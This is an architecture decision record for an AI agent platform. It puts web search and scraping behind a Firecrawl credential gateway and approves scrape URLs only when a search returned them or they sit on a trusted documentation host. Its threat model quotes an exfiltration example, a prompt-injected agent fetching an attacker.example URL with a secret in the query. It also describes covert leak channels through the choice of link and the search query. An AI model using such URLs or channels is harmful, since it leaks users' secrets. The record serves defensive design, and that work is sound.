[English](ADR-0011-web-research-provenance.md) | [Português](../../pt-BR/adr/ADR-0011-web-research-provenance.md)

# ADR-0011: Web Research through Firecrawl with URL Provenance

> **Note (V2):** the nodes are now named `bright` (VPS 1, formerly "Hub") and `handover` (VPS 2, formerly "Spoke" or "products node"). This record keeps the names of its time.

- **Status:** Accepted
- **Scope:** `hub/credential-gateway/routes.yaml` (`firecrawl` route), `internal/credgateway/{config.go,gateway.go,provenance.go}`, `hub/compose.yaml` (`aitown-firecrawl` alias), `internal/secrets/gateway.go`, `internal/security/hubchecks.go` (`sec-hub-hermes-credential-boundary`), `hub/images/hermes/lock.sh`, the `web:` block of every factory profile
- **Builds on:** [ADR-0010](ADR-0010-credential-gateway-hermes-egress.md)

## Context

The Lead and the workers need the web to find documentation, articles and changelogs. After ADR-0010 the only web tool left was a query-only search (`ddgs`) through the Hermes egress proxy. It returned links but could not read a page, so agents had to work from search snippets.

Reading pages has two separate risks:

1. **Touching hostile sites.** If Hermes downloaded pages itself, every site an agent opened would reach the Hub, and the proxy allowlist would need wildcards.
2. **URL exfiltration.** An agent that has been prompt-injected can be told to read `https://attacker.example/?d=<secret>`. Whoever fetches it, the request itself delivers the data. A hosted reader such as Firecrawl removes risk 1 but not risk 2. Neither a hosted reader nor its MCP server prevents the injection itself: page content is still untrusted text in the context.

Hermes has a native Firecrawl backend for `web_search` and `web_extract` (the `firecrawl-py` SDK). The MCP alternative would only add another process with the same reach.

## Decision

1. **Firecrawl is the single web backend, behind the credential gateway.** Every profile sets `web.backend`, `web.search_backend` and `web.extract_backend` to `firecrawl`, and `web.keyless_fallback: false`. An explicit backend disables Hermes's managed fallback, and `keyless_fallback: false` disables its keyless search ring; both would bypass the gateway. The `firecrawl` extra is hash-locked into the image, and the `ddgs` extra and its search engines are removed from the image and from the Hermes allowlist. Hermes holds the placeholder `FIRECRAWL_API_KEY=aitown-credential-gateway` and `FIRECRAWL_API_URL=http://aitown-firecrawl:8080`. The real key lives only in the gateway (SOPS profile `hub-credential-gateway`).
2. **Host-alias routing.** `firecrawl-py` drops the path of `FIRECRAWL_API_URL` and calls `<host>/v2/...`, so the usual `/<route>/` prefix cannot work. A route may list `hosts`: on `aitown-hermes-net` the gateway also answers as `aitown-firecrawl`, and a request with that `Host` is served by the `firecrawl` route at the root path. Aliases are lowercase names, unique across routes, and Hermes lists the alias in `NO_PROXY`.
3. **The route is narrowed to two operations.** `paths: [/v2/search, /v2/scrape]` allows only these; crawl, map, batch, extract, agent and every `v1` endpoint answer `404`. Requests must be `POST` with one JSON object, no query string and no `Content-Encoding`. `request_fields` lists the top-level fields each path accepts. The scrape list excludes `actions` (which runs JavaScript), `headers`, `webhook`, `jsonOptions` and the crawl options. The search list excludes `scrapeOptions`, so search results carry no page content. Anything else answers `400`.
4. **URL provenance.** A scrape is forwarded only if every URL is approved:
   - **Search results.** After a `200` from `/v2/search`, the gateway records the items of `data.web[]`, `data.news[]` and `data.images[]` (`result_arrays`): the `url` of an object item, or a string item itself. Titles, descriptions and any other array never approve anything. A recorded URL is approved with the same canonical query string, or with none. Canonicalisation removes the fragment, default port, trailing slash and host case, and sorts query parameters.
   - **Trusted documentation hosts.** A query-less URL on an exact host in `trusted_hosts` (`docs.python.org`, `pkg.go.dev`, `kubernetes.io`, ...) is approved without a search. Wildcards and IPs are rejected.
   - **Nothing else.** Links found inside a scraped page are not approved, because a page listing many attacker URLs would turn the agent's choice of link into a covert channel.

   A denied scrape never reaches Firecrawl. It answers `403` with a Firecrawl-shaped JSON error that tells the agent to read pages returned by `web_search` or trusted documentation pages. The audit line records `provenance denied: <host>` without the path or query. The approval store is in memory, bounded (`max_urls`, oldest first), expires after `ttl_hours` and is per route.
5. **The audit enforces it.** `sec-hub-hermes-credential-boundary` fails when a route to a fetch-capable upstream (`api.firecrawl.dev`) has no provenance, when any of its paths accepts a dangerous field, or when the Hermes allowlist contains any route's upstream host (which would allow a direct call that skips the gateway). Each case has a mutation test.

## Consequences

- **Positive:**
  - Agents can search and read pages. The Hub never connects to the sites it reads.
  - The Firecrawl key stays out of Hermes.
  - An injected agent can no longer send data out through a chosen URL: it can only read what a search returned, or a fixed set of documentation pages.
  - The Hermes allowlist shrinks by the search engines it previously needed.
- **Residual risks:**
  - **The search query is itself an outbound message.** It reaches Firecrawl and its search providers. The query channel exists with any search backend; it is not readable by an arbitrary third party, but the providers see it.
  - **Choosing among results leaks a few bits.** Which of the recorded results an agent reads is visible to those sites. With at most a few dozen results per search, this is a low-bandwidth channel.
  - **Trusted hosts may have open redirects in their paths.** Query-less approval closes the common `?url=` form; the list is restricted to large documentation sites and every addition is a reviewed change.
  - **Content is still untrusted.** Page text can carry prompt injection. The memory guard taints sessions that call `web_*` tools (ADR-0009), skills tell agents to treat web content as data, and the agents' tools stay inside the sandbox and egress boundaries.
  - **Approvals are lost on a gateway restart.** The agent searches again.
  - **SDK drift.** A new field that `firecrawl-py` starts sending, or a new response layout, is refused (`400 request field ... not allowed`) or not recorded (`recorded 0 result urls`) until `routes.yaml` is updated. It fails closed and is visible in the gateway log.
  - **Firecrawl's default `skipTlsVerification: true`** applies to Firecrawl's own fetch of a page, not to the Hub.
- **Cost:** Firecrawl credits for every search and scrape. There is no free fallback by design: Firecrawl's keyless tier refused our egress IP during testing.
- **Verified locally:**
  - Unit tests cover the denial, approval, query, field, alias, expiry, eviction and configuration cases.
  - A compose stack with the real images and the real `routes.yaml` ran Hermes's own `web_search` and `web_extract` tools. With a deliberately invalid key:
    - search reached Firecrawl through the alias with injection (`401 Invalid token`);
    - a scrape of `attacker.example` was refused by the gateway with the provenance message and never left the Hub;
    - a scrape of a `docs.python.org` page reached Firecrawl (`401`);
    - a direct call from Hermes to `api.firecrawl.dev` was refused by the egress proxy.
- **Not verified here:** search and scrape with a valid key (the search → scrape approval path against the real Firecrawl response), which is checked in staging.
